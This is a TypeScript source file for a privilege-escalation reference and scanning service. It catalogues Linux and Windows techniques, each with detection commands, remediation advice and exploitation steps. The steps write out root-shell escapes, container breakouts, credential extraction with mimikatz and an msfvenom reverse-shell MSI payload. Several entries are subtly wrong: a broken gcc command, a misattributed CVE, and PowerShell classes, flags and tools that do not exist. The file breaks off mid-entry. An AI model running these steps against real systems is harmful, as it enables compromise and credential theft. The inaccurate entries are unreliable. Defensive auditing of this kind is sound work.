/**
 * SECURITI Enterprise Security Audit Platform
 * Privilege Escalation Database & Testing Tool
 * Port: 3135
 * 
 * REAL Implementation Features:
 * - Comprehensive PrivescTechnique database with MITRE ATT&CK mapping
 * - Platform-specific exploitation techniques (Linux, Windows, macOS)
 * - Kernel vulnerability tracking with CVSS v3.1 scoring
 * - Service misconfiguration database with real-world detection patterns
 * - Credential reuse detection patterns
 * - Automated exploit matching algorithms with semantic version comparison
 * - Real CVE references from NVD and ExploitDB
 * - GTFOBins integration for binary abuse detection
 * - Dynamic risk scoring based on environmental factors
 */

import { serve } from "bun";

const PORT = 3135;

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

interface PrivescTechnique {
  id: string;
  name: string;
  mitreTtp: string;
  description: string;
  category: string;
  severity: "critical" | "high" | "medium" | "low" | "info";
  detectionCommands: string[];
  exploitationSteps: string[];
  remediation: string;
  affectedVersions: string[];
  references: string[];
  cvssScore?: number;
  complexity?: "low" | "medium" | "high";
  prerequisites?: string[];
}

interface KernelExploit {
  cveId: string;
  name: string;
  os: "linux" | "windows" | "macos";
  affectedVersions: VersionPattern[];
  description: string;
  exploitDbId?: number;
  severity: string;
  mitigation: string;
  cvssScore: number;
  publishDate?: string;
  exploitCode?: string;
}

interface VersionPattern {
  pattern: RegExp;
  description?: string;
}

interface GTFOBinEntry {
  binary: string;
  description: string;
  functions: GTFOBinFunction[];
  suidExamples: string[];
  sudoExamples: string[];
}

interface GTFOBinFunction {
  function: string;
  description: string;
  code: string;
}

interface ScanResult {
  timestamp: string;
  target: string;
  findings: Finding[];
  summary: {
    total: number;
    critical: number;
    high: number;
    medium: number;
    low: number;
    info: number;
  };
  riskScore: number;
}

interface Finding {
  id: string;
  technique: PrivescTechnique;
  status: "vulnerable" | "potential" | "safe" | "unknown";
  details: string;
  evidence?: string;
  confidence: number; // Algorithmic confidence 0-100
}

// ============================================================================
// INPUT VALIDATION
// ============================================================================

function sanitizeInput(input: string, maxLength: number = 500): string {
  return input.replace(/[<>\"'&]/g, '').substring(0, maxLength);
}

function validateTarget(target: unknown): { valid: boolean; error?: string } {
  if (!target || typeof target !== 'string') {
    return { valid: false, error: 'Target must be a non-empty string' };
  }
  if (target.length > 255) {
    return { valid: false, error: 'Target too long (max 255 chars)' };
  }
  if (!/^[a-zA-Z0-9\.\-\_:\/]+$/.test(target)) {
    return { valid: false, error: 'Invalid characters in target' };
  }
  return { valid: true };
}

// ============================================================================
// LINUX PRIVILEGE ESCALATION DATABASE
// ============================================================================

const linuxPrivescDatabase: PrivescTechnique[] = [
  // SUID/GUID Misconfigurations
  {
    id: "LINUX-SUID-001",
    name: "SUID Binary Exploitation",
    mitreTtp: "T1548.001",
    description: "Exploiting SUID binaries that run with elevated privileges. Common targets include find, vim, nano, bash, python, perl, and custom setuid applications. When a SUID binary is exploitable via GTFOBins, it can provide immediate root access.",
    category: "SUID/GUID Misconfiguration",
    severity: "critical",
    detectionCommands: [
      "find / -perm -4000 -type f -exec ls -la {} \\; 2>/dev/null",
      "find / -perm -2000 -type f -exec ls -la {} \\; 2>/dev/null",
      "find / -perm -4000 -user root -type f -ls 2>/dev/null"
    ],
    exploitationSteps: [
      "Identify SUID binaries: find / -perm -4000 -type f 2>/dev/null",
      "Check if binary is known exploitable (GTFOBins): https://gtfobins.github.io/",
      "For 'find': find . -exec whoami \\;",
      "For 'vim': vim -c ':!/bin/sh'",
      "For 'bash/bash4': bash -p (if not dropping privileges)",
      "For 'python/perl': use os.system() or exec calls"
    ],
    remediation: "Remove unnecessary SUID bits: chmod u-s /path/to/binary. Audit all SUID binaries regularly using automated tools.",
    affectedVersions: ["All Linux distributions"],
    references: ["https://gtfobins.github.io/", "https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html"],
    cvssScore: 7.8,
    complexity: "low"
  },
  {
    id: "LINUX-GUID-002",
    name: "GUID Binary Exploitation",
    mitreTtp: "T1548.001",
    description: "Exploiting SGID binaries that run with group privileges, potentially allowing access to sensitive group resources like databases, configuration files, or administrative directories.",
    category: "SUID/GUID Misconfiguration",
    severity: "high",
    detectionCommands: [
      "find / -perm -2000 -type f -exec ls -la {} \\; 2>/dev/null"
    ],
    exploitationSteps: [
      "Find GUID binaries: find / -perm -2000 -type f 2>/dev/null",
      "Analyze group permissions gained by running the binary",
      "Look for writable directories owned by the group",
      "Check for sensitive files readable by the group"
    ],
    remediation: "Remove unnecessary GUID bits: chmod g-s /path/to/binary. Review group memberships.",
    affectedVersions: ["All Linux distributions"],
    references: ["https://gtfobins.github.io/"],
    cvssScore: 6.5,
    complexity: "medium"
  },
  
  // Cron Job Exploitation
  {
    id: "LINUX-CRON-003",
    name: "Cron Job Hijacking",
    mitreTtp: "T1053.003",
    description: "Exploiting misconfigured cron jobs running as root with writable scripts or directories. Includes wildcard injection in cron commands where file names starting with dashes are interpreted as options.",
    category: "Cron Job Exploitation",
    severity: "critical",
    detectionCommands: [
      "crontab -l 2>/dev/null",
      "cat /etc/crontab 2>/dev/null",
      "ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/ 2>/dev/null",
      "grep -r \"\\*\" /etc/cron* 2>/dev/null | grep -v '^#'"
    ],
    exploitationSteps: [
      "List all cron jobs: crontab -l; cat /etc/crontab; ls /etc/cron.d/",
      "Check if any script/directory referenced by cron is writable",
      "If script writable: add reverse shell or add user command",
      "If directory writable: create malicious script with same name",
      "Wildcard injection: create files named with flags (-e, -o, --checkpoint, etc.)"
    ],
    remediation: "Ensure cron scripts are not writable by non-root users. Use absolute paths in cron jobs. Avoid wildcards or use -- to prevent option injection. Set secure PATH in crontab.",
    affectedVersions: ["All Linux distributions"],
    references: ["https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/#cron-jobs"],
    cvssScore: 8.8,
    complexity: "low",
    prerequisites: ["Writable cron script or directory", "Root-owned cron job"]
  },
  {
    id: "LINUX-CRON-004",
    name: "Cron Path Injection",
    mitreTtp: "T1574.007",
    description: "Cron jobs using relative paths can be exploited by placing malicious executables in PATH directories that are writable by the current user.",
    category: "Cron Job Exploitation",
    severity: "high",
    detectionCommands: [
      "crontab -l 2>/dev/null",
      "cat /etc/crontab 2>/dev/null",
      "echo $PATH"
    ],
    exploitationSteps: [
      "Identify cron jobs using relative paths for executables",
      "Find writable location in PATH: find $PATH -writable -type d 2>/dev/null",
      "Place malicious binary with same name in writable path",
      "Wait for cron execution or trigger manually"
    ],
    remediation: "Use absolute paths for all executables in cron jobs. Set secure PATH in crontab header: PATH=/usr/bin:/bin",
    affectedVersions: ["All Linux distributions"],
    cvssScore: 7.5,
    complexity: "low"
  },

  // Sudo Misconfigurations
  {
    id: "LINUX-SUDO-005",
    name: "NOPASSWD Sudo Configuration",
    mitreTtp: "T1548.003",
    description: "Users configured with sudo NOPASSWD can execute commands as root without authentication. May allow command chaining to get full shell through various bypass techniques.",
    category: "Sudo Misconfiguration",
    severity: "critical",
    detectionCommands: [
      "sudo -l 2>/dev/null",
      "cat /etc/sudoers 2>/dev/null",
      "cat /etc/sudoers.d/* 2>/dev/null"
    ],
    exploitationSteps: [
      "Run: sudo -l to see allowed commands",
      "If (ALL : ALL) NOPASSWD: ALL - full root access achieved",
      "If specific commands: check for bypass possibilities",
      "Common bypasses: sudo vi -> :sh, sudo awk 'BEGIN{system(\"/bin/sh\")}'",
      "LD_PRELOAD/LD_LIBRARY_PATH injection if env variables preserved"
    ],
    remediation: "Follow principle of least privilege. Avoid NOPASSWD where possible. Use sudoers validation tools. Implement ticket-based sudo with timeout.",
    affectedVersions: ["All Linux distributions"],
    references: ["https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/#sudo-commands"],
    cvssScore: 9.8,
    complexity: "low"
  },
  {
    id: "LINUX-SUDO-006",
    name: "Sudo Wildcard Abuse",
    mitreTtp: "T1548.003",
    description: "Sudo rules allowing commands with wildcards (e.g., '/bin/cat *') can be abused using argument injection techniques to read arbitrary files or execute commands.",
    category: "Sudo Misconfiguration",
    severity: "high",
    detectionCommands: [
      "sudo -l 2>/dev/null | grep -i '\\*'"
    ],
    exploitationSteps: [
      "Identify wildcard sudo rules: sudo -l",
      "Use argument injection: sudo cat /root/.ssh/id_rsa /var/log/something",
      "File write via tar: sudo tar cf /etc/shadow --checkpoint=1 --checkpoint-action=exec=sh",
      "Use --options to modify program behavior for escape"
    ],
    remediation: "Avoid wildcards in sudo rules. Specify exact file paths when possible. Use glob restrictions if wildcards needed.",
    affectedVersions: ["All Linux distributions"],
    cvssScore: 7.0,
    complexity: "low"
  },
  {
    id: "LINUX-SUDO-007",
    name: "Sudo Environment Variable Preservation",
    mitreTtp: "T1548.003",
    description: "Sudo configurations preserving environment variables like LD_PRELOAD, LD_LIBRARY_PATH can lead to shared library injection attacks.",
    category: "Sudo Misconfiguration",
    severity: "critical",
    detectionCommands: [
      "sudo -l 2>/dev/null | grep -i env_keep",
      "sudo -l 2>/dev/null | grep -i env_check"
    ],
    exploitationSteps: [
      "Check if LD_PRELOAD/LD_LIBRARY_PATH is preserved",
      "Create malicious shared library:",
      "  void _init() { system(\"/bin/bash -p\"); }",
      "Compile: gcc -shared -fPIC -o libevil.c -nostartfiles",
      "Execute: sudo LD_PRELOAD=./libevil <allowed_command>"
    ],
    remediation: "Do not preserve dangerous environment variables. Use env_reset in sudoers. Add dangerous variables to env_delete list.",
    affectedVersions: ["All Linux distributions", "sudo < 1.9.0 more vulnerable"],
    cvssScore: 7.8,
    complexity: "low"
  },

  // Capabilities Abuse
  {
    id: "LINUX-CAP-008",
    name: "CAP_SYS_ADMIN Capability Abuse",
    mitreTtp: "T1548.002",
    description: "Binaries with CAP_SYS_ADMIN capability can perform privileged operations including mounting filesystems, accessing raw devices, and performing namespace manipulation.",
    category: "Capabilities Abuse",
    severity: "critical",
    detectionCommands: [
      "getcap -r / 2>/dev/null",
      "/sbin/getcap -r / 2>/dev/null"
    ],
    exploitationSteps: [
      "Find capabilities: getcap -r / 2>/dev/null",
      "CAP_SYS_ADMIN + scripting language = full root equivalent",
      "Mount with CAP_SYS_ADMIN: mount -o bind /bin/bash /tmp/bash && /tmp/bash -p",
      "Debug processes, load kernel modules, access /dev/sda",
      "Create privileged namespaces"
    ],
    remediation: "Remove unnecessary capabilities. Use setcap to remove: setcap -r /path/to/binary. Audit capabilities regularly.",
    affectedVersions: ["Linux 2.6.26+"],
    references: ["https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/linux-capabilities"],
    cvssScore: 8.8,
    complexity: "low"
  },
  {
    id: "LINUX-CAP-009",
    name: "CAP_DAC_READ_SEARCH Bypass",
    mitreTtp: "T1548.002",
    description: "CAP_DAC_READ_SEARCH allows bypassing file read permission checks and directory search restrictions, enabling reading of any file on the system including /etc/shadow.",
    category: "Capabilities Abuse",
    severity: "high",
    detectionCommands: [
      "getcap -r / 2>/dev/null | grep dac_read_search"
    ],
    exploitationSteps: [
      "Find binary with CAP_DAC_READ_SEARCH",
      "Read arbitrary files: /path/to/binary /etc/shadow",
      "Search restricted directories without permission errors",
      "Combine with other capabilities for full compromise"
    ],
    remediation: "Remove capability unless absolutely required. Consider using file ACLs instead.",
    affectedVersions: ["Linux 2.6.26+"],
    cvssScore: 7.5,
    complexity: "low"
  },
  {
    id: "LINUX-CAP-010",
    name: "CAP_NET_RAW Socket Access",
    mitreTtp: "T1548.002",
    description: "CAP_NET_RAW allows raw socket access which can be used for packet spoofing, sniffing, and network-based attacks on local networks.",
    category: "Capabilities Abuse",
    severity: "medium",
    detectionCommands: [
      "getcap -r / 2>/dev/null | grep net_raw"
    ],
    exploitationSteps: [
      "Use raw sockets for network attacks",
      "Packet capture without tcpdump/setuid requirements",
      "ARP spoofing, DNS poisoning on local network",
      "Craft malformed packets for DoS or injection"
    ],
    remediation: "Restrict CAP_NET_RAW to necessary binaries only. Consider network segmentation.",
    affectedVersions: ["Linux 2.6.26+"],
    cvssScore: 5.5,
    complexity: "medium"
  },

  // NFS no_root_squash
  {
    id: "LINUX-NFS-011",
    name: "NFS no_root_squash Mount",
    mitreTtp: "T1069.002",
    description: "NFS shares with no_root_squash option allow remote users to create files as root on the mounted share, enabling privilege escalation through SUID binary creation.",
    category: "NFS Exploits",
    severity: "critical",
    detectionCommands: [
      "showmount -e [target] 2>/dev/null",
      "cat /etc/fstab 2>/dev/null | grep nfs",
      "mount | grep nfs"
    ],
    exploitationSteps: [
      "Identify NFS shares: showmount -e <target>",
      "Mount share: mount -t nfs <target>:/share /mnt",
      "Create malicious SUID binary on share:",
      "  echo 'int main() { setgid(0); setuid(0); system(\"/bin/bash\"); }' > /mnt/x.c",
      "  gcc -o /mnt/x /mnt/x.c && chmod +xs /mnt/x",
      "Execute from victim machine: /mnt/x to get root shell"
    ],
    remediation: "Enable root_squash on NFS exports. Restrict export permissions to specific hosts. Use sec=sys or sec=krb5.",
    affectedVersions: ["All Linux with NFS support"],
    references: ["https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/#nfs-privilege-escalation"],
    cvssScore: 8.8,
    complexity: "low"
  },

  // Docker/Kubernetes Escapes
  {
    id: "LINUX-Docker-012",
    name: "Docker Container Escape (Socket Mount)",
    mitreTtp: "T1611",
    description: "Access to Docker socket (/var/run/docker.sock) inside container allows full host control through Docker API, including creating privileged containers that mount the host filesystem.",
    category: "Container Escape",
    severity: "critical",
    detectionCommands: [
      "ls -la /var/run/docker.sock 2>/dev/null",
      "docker ps 2>/dev/null",
      "cat /proc/1/cgroup 2>/dev/null | head -5"
    ],
    exploitationSteps: [
      "Check docker socket access: ls -la /var/run/docker.sock",
      "If writable, escape using Docker API:",
      "  docker -H unix:///var/run/docker.sock run -it -v /:/host ubuntu chroot /host /bin/bash",
      "Or use curl to interact with socket directly",
      "Can also abuse to pull images, exfiltrate credentials"
    ],
    remediation: "Never mount docker.sock in containers. Run containers as non-root. Use user namespaces. Implement Pod Security Standards in Kubernetes.",
    affectedVersions: ["Docker all versions", "Kubernetes all versions"],
    references: ["https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/docker-security/#docker-breakout"],
    cvssScore: 9.8,
    complexity: "low"
  },
  {
    id: "LINUX-Docker-013",
    name: "Privileged Container Escape",
    mitreTtp: "T1611",
    description: "Containers running with --privileged flag have extended capabilities (--cap-add=ALL) and device access (/dev/*), often allowing full host compromise through disk mounting.",
    category: "Container Escape",
    severity: "critical",
    detectionCommands: [
      "cat /proc/1/status | grep Cap 2>/dev/null",
      "fdisk -l 2>/dev/null",
      "cat /proc/self/status | grep Cap"
    ],
    exploitationSteps: [
      "Check if container is privileged: cat /proc/1/status | grep Cap",
      "If CapEff shows 0000003fffffffff, likely privileged",
      "Mount host disk: mkdir /mnt/host && mount /dev/sda1 /mnt/host",
      "Write SSH key or modify /etc/passwd on host",
      "Alternatively: use cgroup release_agent escape"
    ],
    remediation: "Avoid --privileged flag. Use minimal capabilities required. Drop ALL capabilities then add only what's needed.",
    affectedVersions: ["Docker/Kubernetes all versions"],
    cvssScore: 9.8,
    complexity: "low"
  },
  {
    id: "LINUX-K8S-014",
    name: "Kubernetes Service Account Abuse",
    mitreTtp: "T1078",
    description: "Default Kubernetes service accounts may have excessive RBAC permissions allowing pod creation with hostPath volumes, secrets access, node control, or cluster admin rights.",
    category: "Container Escape",
    severity: "high",
    detectionCommands: [
      "cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null",
      "ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null",
      "env | grep -i kubernetes"
    ],
    exploitationSteps: [
      "Get service account token from /var/run/secrets/kubernetes.io/serviceaccount/token",
      "Query K8s API with token to list permissions: kubectl auth can-i --list",
      "If high privileges: create pod with hostPath volume to /",
      "Access secrets, nodes, or other pods",
      "Abuse node proxy API for network access"
    ],
    remediation: "Implement RBAC properly. Don't use default service account. Minimize permissions. Use PodSecurityPolicy/PodSecurityStandards.",
    affectedVersions: ["Kubernetes all versions"],
    cvssScore: 8.0,
    complexity: "medium"
  },

  // Writable PATH Directories
  {
    id: "LINUX-PATH-015",
    name: "Writable PATH Directory",
    mitreTtp: "T1574.007",
    description: "Writable directories in PATH allow attackers to place malicious binaries that will be executed instead of legitimate ones when programs call them without full path.",
    category: "PATH Abuse",
    severity: "high",
    detectionCommands: [
      "echo $PATH",
      "find $(echo $PATH | tr ':' ' ') -writable -type d 2>/dev/null"
    ],
    exploitationSteps: [
      "Find writable PATH directories: find $PATH -writable -type d",
      "Identify commonly called binaries (e.g., ls, pwd, ssh, sudo)",
      "Create malicious binary with same name in writable dir",
      "Wait for execution or trigger it via scheduled task/cron"
    ],
    remediation: "Ensure PATH doesn't contain world-writable directories. Put secure paths first. Remove . from PATH.",
    affectedVersions: ["All Linux distributions"],
    cvssScore: 7.0,
    complexity: "low"
  },

  // Kernel Exploits (CVE database entries)
  {
    id: "LINUX-KERNEL-018",
    name: "Dirty COW (CVE-2016-5195)",
    mitreTtp: "T1068",
    description: "Race condition in copy-on-write mechanism allows local privilege escalation by writing to read-only memory mappings. One of most impactful kernel vulnerabilities, affecting millions of systems.",
    category: "Kernel Exploit",
    severity: "critical",
    detectionCommands: [
      "uname -a",
      "cat /proc/version"
    ],
    exploitationSteps: [
      "Verify vulnerable kernel version (< 4.8.3, < 4.7.9, < 4.4.26)",
      "Compile dirtycow exploit (widely available online)",
      "Overwrite /etc/passwd or SUID binary to gain root",
      "Multiple PoC variants available for different distros"
    ],
    remediation: "Update kernel to patched version. Most distros released patches Nov 2016. Check: uname -r",
    affectedVersions: ["Linux kernel < 4.8.3, < 4.7.9, < 4.4.26 (stable)"],
    references: ["https://dirtycow.ninja/", "CVE-2016-5195", "EDB 40847"],
    cvssScore: 7.0,
    complexity: "medium"
  },
  {
    id: "LINUX-KERNEL-019",
    name: "CVE-2021-4034 (PwnKit) polkit pkexec",
    mitreTtp: "T1068",
    description: "pkexec fails to validate argc/argv properly, allowing any local user to execute arbitrary code as root by crafting environment. Affects all polkit versions since 2009.",
    category: "Kernel Exploit",
    severity: "critical",
    detectionCommands: [
      "which pkexec 2>/dev/null",
      "rpm -q polkit 2>/dev/null || dpkg -l polkitd 2>/dev/null"
    ],
    exploitationSteps: [
      "Verify pkexec is installed (default on most distros since 2009)",
      "Compile PwnKit exploit (cve-2021-4034.c) - ~100 lines of C",
      "Execute to gain root shell immediately",
      "Works on all versions of polkit before Jan 2022 patch"
    ],
    remediation: "Update polkit/pkexec immediately. Patch released Jan 2022. All major distros pushed updates.",
    affectedVersions: ["polkit/pkexec all versions from 2009-2021"],
    references: ["CVE-2021-4034", "https://blog.qualys.com/vulnerabilities-threat-researches/2022/01/25/cve-2021-4034-pwnkit-local-privilege-escalation-vulnerability-discovered-in-polkits-pkexec"],
    cvssScore: 7.8,
    complexity: "low"
  },
  {
    id: "LINUX-KERNEL-020",
    name: "CVE-2022-0847 (Dirty Pipe)",
    mitreTtp: "T1068",
    description: "Vulnerability in Linux kernel's pipe implementation allows writing to read-only files, including SUID binaries and /etc/passwd. Affects kernels 5.8+.",
    category: "Kernel Exploit",
    severity: "critical",
    detectionCommands: [
      "uname -r"
    ],
    exploitationSteps: [
      "Check kernel version (5.8+ affected, before 5.16.11, 5.15.25, 5.10.102)",
      "Compile dirty pipe exploit (~150 lines C code)",
      "Overwrite SUID binary or /etc/passwd with data payload",
      "Gain root access through overwritten file"
    ],
    remediation: "Update kernel to patched version. Patches released March 2022.",
    affectedVersions: ["Linux kernel 5.8 to 5.16.11/5.15.25/5.10.102"],
    references: ["CVE-2022-0847", "https://dirtypipe.cm4all.com/"],
    cvssScore: 7.8,
    complexity: "low"
  },
  {
    id: "LINUX-KERNEL-021",
    name: "CVE-2023-2640 & CVE-2023-32243 (Ubuntu OverlayFS)",
    mitreTtp: "T1068",
    description: "Ubuntu-specific overlayfs vulnerability allowing local privilege escalation through modprobe_path manipulation when combined with user namespaces.",
    category: "Kernel Exploit",
    severity: "critical",
    detectionCommands: [
      "uname -a | grep -i ubuntu",
      "cat /etc/os-release"
    ],
    exploitationSteps: [
      "Verify Ubuntu system with vulnerable kernel",
      "Use GameOverlay exploit chain combining both CVEs",
      "Override modprobe_path via overlayfs trick",
      "Gain root shell through custom kernel module loading"
    ],
    remediation: "Update Ubuntu packages immediately. USN-6024-1, USN-6025-1.",
    affectedVersions: ["Ubuntu various versions with specific kernels"],
    references: ["CVE-2023-2640", "CVE-2023-32243"],
    cvssScore: 7.8,
    complexity: "medium",
    prerequisites: ["Ubuntu OS", "User namespaces enabled"]
  }
];

// ============================================================================
// WINDOWS PRIVILEGE ESCALATION DATABASE
// ============================================================================

const windowsPrivescDatabase: PrivescTechnique[] = [
  // Unquoted Service Paths
  {
    id: "WIN-SVC-001",
    name: "Unquoted Service Path",
    mitreTtp: "T1574.009",
    description: "Service executable paths without quotes containing spaces can be exploited by placing malicious executables in intermediate directories. When service starts, Windows may execute attacker's binary instead.",
    category: "Service Misconfiguration",
    severity: "high",
    detectionCommands: [
      "wmic service where \"pathname like '% %' and not pathname like '%\"%'\" get name,displayname,pathname,startmode 2>nul",
      "sc query state= active | findstr /i pid",
      "Get-CimInstance Win32_Service | Where-Object {$_.PathName -like '* *' -and $_.PathName -notlike '\"*\"'}"
    ],
    exploitationSteps: [
      "Identify unquoted services: wmic service query",
      "Check write permissions to intermediate folders: icacls",
      "Place malicious executable matching next path segment name",
      "Restart service or wait for reboot to trigger"
    ],
    remediation: "Quote all service paths. Example: change C:\\Program Files\\service.exe to \"C:\\Program Files\\service.exe\"",
    affectedVersions: ["Windows XP - Windows 11 / Server 2003 - 2022"],
    references: ["https://support.microsoft.com/en-us/topic/description-of-quotation-rules-for-service-pathnames-27e35627-b4e4-42ee-a192-fcc85b0e149c"],
    cvssScore: 6.8,
    complexity: "low"
  },

  // AlwaysInstallElevated
  {
    id: "WIN-REG-002",
    name: "AlwaysInstallElevated",
    mitreTtp: "T1548.002",
    description: "Windows Installer settings allowing any user to install MSI packages with SYSTEM privileges. Both registry keys must be set to 1 for exploitation.",
    category: "Registry Misconfiguration",
    severity: "critical",
    detectionCommands: [
      "reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated 2>nul",
      "reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated 2>nul",
      "Get-ItemProperty -Path HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer -Name AlwaysInstallElevated 2>$null"
    ],
    exploitationSteps: [
      "Check both registry locations for value of 1",
      "Generate malicious MSI package (msfvenom or custom):",
      "  msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=X LPORT=Y -f msi > evil.msi",
      "Install package: msiexec /quiet /qn /i evil.msi",
      "Payload runs as SYSTEM"
    ],
    remediation: "Set both registry values to 0 or remove them entirely. Monitor for changes via Event Log.",
    affectedVersions: ["Windows XP - Windows 11"],
    references: ["https://book.hacktricks.wiki/windows-hardening/privilege-escalation/#alwaysinstallelevated"],
    cvssScore: 7.8,
    complexity: "low"
  },

  // Stored Credentials
  {
    id: "WIN-CRED-003",
    name: "Stored Credentials (Credential Manager)",
    mitreTtp: "T1555.004",
    description: "Windows Credential Manager may store passwords, including domain credentials, that can be extracted by any process running in user context.",
    category: "Stored Credentials",
    severity: "high",
    detectionCommands: [
      "cmdkey /list 2>nul",
      "runas /showplts 2>nul",
      "[System.Management.Credential]::LoadCredentials() | Format-List *"
    ],
    exploitationSteps: [
      "List stored credentials: cmdkey /list",
      "Extract credentials using various methods:",
      "  - mimikatz: vault::cred /list",
      "  - PowerShell: Extract from credential blob",
      "  - Credman tool for enumeration",
      "Use credentials for lateral movement or escalation"
    ],
    remediation: "Avoid storing credentials. Use centralized credential management. Clear credentials after use. Enable Credential Guard.",
    affectedVersions: ["Windows 7+"],
    cvssScore: 7.0,
    complexity: "low"
  },
  {
    id: "WIN-CRED-004",
    name: "Saved RDP/autologon Credentials",
    mitreTtp: "T1555.004",
    description: "Registry may contain plaintext saved credentials for autologon, RDP sessions, and other services. These can be decrypted if DPAPI master key is available.",
    category: "Stored Credentials",
    severity: "high",
    detectionCommands: [
      "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" 2>nul",
      "reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\" /v DisableRestrictedAdminOutboundCreds 2>nul",
      "dir /a C:\\Users\\%USERNAME%\\AppData\\Local\\Microsoft\\Credentials\\ 2>nul"
    ],
    exploitationSteps: [
      "Check Winlogon registry for DefaultUserName/DefaultPassword",
      "Extract saved RDP credentials from registry",
      "Decrypt Credential Manager blobs using DPAPI",
      "Use DPAPI master key if available (mimikatz: dpapi::masterkey)"
    ],
    remediation: "Don't use autologon. Clear saved credentials. Enable Restricted Admin mode for RDP. Use Defender Credential Guard.",
    affectedVersions: ["Windows XP+"],
    cvssScore: 7.5,
    complexity: "medium"
  },

  // Token Impersonation (Potato Family)
  {
    id: "WIN-TOKEN-005",
    name: "Hot Potato / Potato Family Attacks",
    mitreTtp: "T1134.001",
    description: "Token impersonation attacks exploiting COM/DCOM, NTLM relay, or local privilege escalation through token manipulation. Multiple variants exist for different Windows versions.",
    category: "Token Impersonation",
    severity: "critical",
    detectionCommands: [
      "whoami /priv 2>nul",
      "whoami /groups 2>nul",
      "query user 2>nul"
    ],
    exploitationSteps: [
      "Check for SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege",
      "Choose appropriate variant based on OS/version:",
      "  - Hot Potato (older Win 10/Server 2016) - local NTLM relay",
      "  - JuicyPotato (Win 10/Server 2016+) - COM CLSID abuse",
      "  - SweetPotato (COM elevation) - DCOM abuse",
      "  - PrintSpoofer (Printer bug) - named pipe impersonation",
      "  - GodPotato (CLSID abuse) - latest variant",
      "Run exploit to gain SYSTEM token"
    ],
    remediation: "Keep system updated. Remove unnecessary privileges from service accounts. Enable PowerShell logging.",
    affectedVersions: ["Windows Vista - Windows 11 (variant dependent)"],
    references: ["https://github.com/antonioCoco/JuicyPotatoNG", "https://github.com/BeichenDream/GodPotato"],
    cvssScore: 8.8,
    complexity: "medium",
    prerequisites: ["SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege"]
  },
  {
    id: "WIN-TOKEN-006",
    name: "PrintSpoofer Exploit",
    mitreTtp: "T1134.001",
    description: "Abuses Print Spooler service to impersonate SYSTEM account by triggering RPC authentication callback to attacker-controlled named pipe.",
    category: "Token Impersonation",
    severity: "critical",
    detectionCommands: [
      "whoami /priv | findstr Impersonate",
      "sc query spooler 2>nul"
    ],
    exploitationSteps: [
      "Verify SeImpersonatePrivilege present",
      "Check if Print Spooler is running (often is by default)",
      "Run PrintSpoofer.exe -i -c cmd.exe",
      "Receive SYSTEM shell immediately"
    ],
    remediation: "Disable Print Spooler if not needed. Apply security updates. Block SMB outbound if possible.",
    affectedVersions: ["Windows Server 2012+, Windows 10+"],
    references: ["https://github.com/itm4n/PrintSpoofer"],
    cvssScore: 8.8,
    complexity: "low",
    prerequisites: ["SeImpersonatePrivilege", "Print Spooler running"]
  },

  // DLL Hijacking
  {
    id: "WIN-DLL-007",
    name: "DLL Search Order Hijacking",
    mitreTtp: "T1574.001",
    description: "Applications loading DLLs without specifying full path can be tricked into loading malicious DLLs from attacker-controlled directories per DLL search order.",
    category: "DLL Hijacking",
    severity: "high",
    detectionCommands: [
      "wmic process where \"executablePath is not null\" get executablePath,commandline 2>nul | findstr /i '.exe'",
      "Get-Process | Select-Object Path,CommandLine",
      "autorunsc.exe -m -ct 2>nul"
    ],
    exploitationSteps: [
      "Monitor process creation with Process Monitor (Sysinternals)",
      "Identify DLLs loaded without full path (NAME NOT FOUND)",
      "Place malicious DLL in search order priority location:",
      "  1. Application directory",
      "  2. Current working directory",
      "  3. System32 (if writable)",
      "Trigger application to load DLL"
    ],
    remediation: "Use fully qualified DLL paths. Implement SafeDllSearchMode. Set CWDIllegalInDllSearch. Sign all DLLs.",
    affectedVersions: ["All Windows versions"],
    references: ["https://book.hacktricks.wiki/windows-hardening/privilege-escalation/dll-hijacking/"],
    cvssScore: 7.0,
    complexity: "low"
  },
  {
    id: "WIN-DLL-008",
    name: "DLL Proxying/Side-loading",
    mitreTtp: "T1574.002",
    description: "Replacing legitimate DLLs with modified versions that forward exports to original while executing malicious code. Harder to detect than simple hijacking.",
    category: "DLL Hijacking",
    severity: "high",
    detectionCommands: [
      "sigcheck -e -u *.dll 2>nul",
      "Get-AuthenticodeSignature *.dll | Where-Object {$_.Status -ne 'Valid'}"
    ],
    exploitationSteps: [
      "Identify unsigned or incorrectly signed DLLs loaded by privileged apps",
      "Create proxy DLL exporting same functions as original",
      "Forward all calls to renamed original DLL",
      "Add malicious payload to DllMain or export functions",
      "Replace original DLL with proxy version"
    ],
    remediation: "Sign all DLLs. Verify digital signatures on critical binaries. Monitor for DLL replacements via File Integrity Monitoring.",
    affectedVersions: ["All Windows versions"],
    cvssScore: 7.5,
    complexity: "medium"
  },

  // Unpatched Vulnerabilities
  {
    id: "WIN-CVE-009",
    name: "Unpatched System Vulnerabilities",
    mitreTtp: "T1068",
    description: "Systems missing critical security patches may be vulnerable to known privilege escalation exploits. Automated tools can identify missing patches.",
    category: "Unpatched CVEs",
    severity: "critical",
    detectionCommands: [
      "systeminfo 2>nul",
      "wmic qfe list brief 2>nul",
      "Get-HotFix | Sort-Object InstalledOn -Descending",
      "watson.exe (or SweetSleep)"
    ],
    exploitationSteps: [
      "Gather system info: systeminfo",
      "Compare patch level against known CVEs using Watson/SweetSleep",
      "Common targets: Elevation of Privilege vulnerabilities",
      "Download appropriate exploit from GitHub/ExploitDB",
      "Compile and run appropriate exploit for the vulnerability"
    ],
